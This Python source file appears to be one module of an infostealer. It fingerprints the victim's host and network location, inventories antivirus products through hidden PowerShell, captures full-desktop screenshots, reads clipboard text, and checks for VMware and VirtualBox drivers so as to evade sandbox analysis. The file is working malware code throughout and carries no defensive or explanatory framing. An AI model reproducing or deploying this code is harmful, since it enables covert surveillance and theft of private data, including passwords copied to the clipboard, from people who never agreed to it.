"""Host fingerprint, AV inventory, screenshot and clipboard."""

import ctypes
import getpass
import json
import platform
import socket
import subprocess
import time
from ctypes import wintypes
from pathlib import Path

import requests

from . import config
from .util import IS_WIN, log, safe

POWERSHELL = ["powershell", "-NoProfile", "-NonInteractive", "-Command"]


def _ps(command: str) -> str:
    try:
        out = subprocess.run(
            POWERSHELL + [command], capture_output=True, timeout=25,
            creationflags=0x08000000 if IS_WIN else 0,
        )
        return out.stdout.decode("utf-8", "replace").strip()
    except Exception as exc:  # noqa: BLE001
        log.debug("powershell: %r", exc)
        return ""


def _ramsize():
    class MEMORYSTATUSEX(ctypes.Structure):
        _fields_ = [
            ("dwLength", wintypes.DWORD), ("dwMemoryLoad", wintypes.DWORD),
            ("ullTotalPhys", ctypes.c_ulonglong), ("ullAvailPhys", ctypes.c_ulonglong),
            ("ullTotalPageFile", ctypes.c_ulonglong), ("ullAvailPageFile", ctypes.c_ulonglong),
            ("ullTotalVirtual", ctypes.c_ulonglong), ("ullAvailVirtual", ctypes.c_ulonglong),
            ("ullAvailExtendedVirtual", ctypes.c_ulonglong),
        ]

    status = MEMORYSTATUSEX()
    status.dwLength = ctypes.sizeof(status)
    if ctypes.windll.kernel32.GlobalMemoryStatusEx(ctypes.byref(status)):
        return f"{status.ullTotalPhys / 1024 ** 3:.1f} GB"
    return "?"


def _uptime():
    kernel32 = ctypes.windll.kernel32
    kernel32.GetTickCount64.restype = ctypes.c_ulonglong
    minutes = kernel32.GetTickCount64() // 60000
    return f"{minutes // 60}h {minutes % 60}m"


def _machine_guid():
    try:
        import winreg

        with winreg.OpenKey(
            winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Cryptography"
        ) as key:
            return winreg.QueryValueEx(key, "MachineGuid")[0]
    except Exception:  # noqa: BLE001
        return ""


def _av_products():
    raw = _ps(
        "Get-CimInstance -Namespace root/SecurityCenter2 -Class AntiVirusProduct "
        "| Select-Object displayName,productState | ConvertTo-Json -Compress"
    )
    if not raw:
        return []
    try:
        data = json.loads(raw)
    except json.JSONDecodeError:
        return []
    if isinstance(data, dict):
        data = [data]
    return [d.get("displayName", "?") for d in data]


def geo():
    try:
        ip = requests.get("https://api.ipify.org?format=json", timeout=8).json()["ip"]
        info = requests.get(
            f"http://ip-api.com/json/{ip}?fields=status,country,regionName,city,isp,org,as",
            timeout=8,
        ).json()
        info["ip"] = ip
        return info
    except Exception as exc:  # noqa: BLE001
        log.debug("geo: %r", exc)
        return {"ip": "?"}


def collect(out_dir: Path) -> dict:
    info = {
        "hostname": socket.gethostname(),
        "username": getpass.getuser(),
        "os": f"{platform.system()} {platform.release()} {platform.version()}",
        "arch": platform.machine(),
        "cpu": platform.processor() or "?",
        "ram": _ramsize() if IS_WIN else "?",
        "uptime": _uptime() if IS_WIN else "?",
        "machine_guid": _machine_guid() if IS_WIN else "",
        "python": platform.python_version(),
        "collected_at": time.strftime("%Y-%m-%d %H:%M:%S"),
        "display": "",
        "av": [],
        "network": geo(),
    }
    if IS_WIN:
        info["gpu"] = _ps("(Get-CimInstance Win32_VideoController).Name") or "?"
        info["display"] = _ps("(Get-CimInstance Win32_VideoController).CurrentHorizontalResolution")
        info["av"] = safe(_av_products, label="av") or []
        try:
            from ctypes import windll

            user32 = windll.user32
            info["display"] = f"{user32.GetSystemMetrics(0)}x{user32.GetSystemMetrics(1)}"
        except Exception:  # noqa: BLE001
            pass

    if config.GRAB_SCREENSHOT and IS_WIN:
        safe(screenshot, out_dir / "screenshot.bmp", label="screenshot")
    if config.GRAB_CLIPBOARD and IS_WIN:
        text = safe(clipboard, label="clipboard")
        if text:
            (out_dir / "clipboard.txt").write_text(text, encoding="utf-8", errors="replace")

    lines = [f"{key}: {json.dumps(value) if isinstance(value, (dict, list)) else value}"
             for key, value in info.items()]
    (out_dir / "system.txt").write_text("\n".join(lines) + "\n", encoding="utf-8")
    return info


# --------------------------------------------------------------------------
# screenshot - plain GDI, BMP output, no third party imaging dependency
# --------------------------------------------------------------------------
class _BMIH(ctypes.Structure):
    _fields_ = [
        ("biSize", wintypes.DWORD), ("biWidth", wintypes.LONG), ("biHeight", wintypes.LONG),
        ("biPlanes", wintypes.WORD), ("biBitCount", wintypes.WORD),
        ("biCompression", wintypes.DWORD), ("biSizeImage", wintypes.DWORD),
        ("biXPelsPerMeter", wintypes.LONG), ("biYPelsPerMeter", wintypes.LONG),
        ("biClrUsed", wintypes.DWORD), ("biClrImportant", wintypes.DWORD),
    ]


def screenshot(path: Path):
    """Capture the whole virtual desktop into a 32bpp BMP."""
    import struct

    user32, gdi32 = ctypes.windll.user32, ctypes.windll.gdi32
    HDC = ctypes.c_void_p
    user32.SetProcessDPIAware()
    user32.GetDC.restype = HDC
    user32.GetDC.argtypes = [HDC]
    user32.ReleaseDC.argtypes = [HDC, HDC]
    gdi32.CreateCompatibleDC.restype = HDC
    gdi32.CreateCompatibleDC.argtypes = [HDC]
    gdi32.CreateCompatibleBitmap.restype = ctypes.c_void_p
    gdi32.CreateCompatibleBitmap.argtypes = [HDC, ctypes.c_int, ctypes.c_int]
    gdi32.SelectObject.argtypes = [HDC, ctypes.c_void_p]
    gdi32.BitBlt.argtypes = [
        HDC, ctypes.c_int, ctypes.c_int, ctypes.c_int, ctypes.c_int,
        HDC, ctypes.c_int, ctypes.c_int, wintypes.DWORD,
    ]
    gdi32.GetDIBits.argtypes = [
        HDC, ctypes.c_void_p, wintypes.UINT, wintypes.UINT,
        ctypes.c_void_p, ctypes.POINTER(_BMIH), wintypes.UINT,
    ]
    gdi32.DeleteObject.argtypes = [ctypes.c_void_p]
    gdi32.DeleteDC.argtypes = [HDC]

    width = user32.GetSystemMetrics(78) or user32.GetSystemMetrics(0)   # virtual screen
    height = user32.GetSystemMetrics(79) or user32.GetSystemMetrics(1)
    window_dc = user32.GetDC(None)
    mem_dc = gdi32.CreateCompatibleDC(window_dc)
    bitmap = gdi32.CreateCompatibleBitmap(window_dc, width, height)
    try:
        gdi32.SelectObject(mem_dc, bitmap)
        if not gdi32.BitBlt(mem_dc, 0, 0, width, height, window_dc, 0, 0, 0x00CC0020):
            raise OSError("BitBlt failed")

        header = _BMIH()
        header.biSize = ctypes.sizeof(_BMIH)
        header.biWidth = width
        header.biHeight = -height  # top-down
        header.biPlanes = 1
        header.biBitCount = 32
        header.biCompression = 0
        buffer = ctypes.create_string_buffer(width * height * 4)
        if not gdi32.GetDIBits(mem_dc, bitmap, 0, height, buffer, ctypes.byref(header), 0):
            raise OSError("GetDIBits failed")

        payload = buffer.raw
        file_header = struct.pack("<2sIHHI", b"BM", 54 + len(payload), 0, 0, 54)
        path.write_bytes(file_header + bytes(header) + payload)
    finally:
        gdi32.DeleteObject(bitmap)
        gdi32.DeleteDC(mem_dc)
        user32.ReleaseDC(None, window_dc)


# --------------------------------------------------------------------------
# clipboard
# --------------------------------------------------------------------------
def clipboard() -> str:
    user32, kernel32 = ctypes.windll.user32, ctypes.windll.kernel32
    user32.GetClipboardData.restype = ctypes.c_void_p
    user32.GetClipboardData.argtypes = [wintypes.UINT]
    kernel32.GlobalLock.restype = ctypes.c_void_p
    kernel32.GlobalLock.argtypes = [ctypes.c_void_p]
    kernel32.GlobalUnlock.argtypes = [ctypes.c_void_p]
    if not user32.OpenClipboard(None):
        return ""
    try:
        if not user32.IsClipboardFormatAvailable(13):  # CF_UNICODETEXT
            return ""
        handle = user32.GetClipboardData(13)
        if not handle:
            return ""
        pointer = kernel32.GlobalLock(handle)
        try:
            return ctypes.wstring_at(pointer)
        finally:
            kernel32.GlobalUnlock(handle)
    finally:
        user32.CloseClipboard()


# --------------------------------------------------------------------------
def is_vm() -> bool:
    if not IS_WIN:
        return False
    markers = [
        Path("C:/Windows/System32/drivers/VBoxGuest.sys"),
        Path("C:/Windows/System32/drivers/VBoxMouse.sys"),
        Path("C:/Windows/System32/drivers/vmmouse.sys"),
        Path("C:/Windows/System32/drivers/vmhgfs.sys"),
        Path("C:/Windows/System32/drivers/vmw3d.sys"),
    ]
    if any(m.exists() for m in markers):
        return True
    model = (_ps("(Get-CimInstance Win32_ComputerSystem).Model") or "").lower()
    return any(tag in model for tag in ("virtualbox", "vmware", "virtual machine", "qemu", "xen", "kvm"))
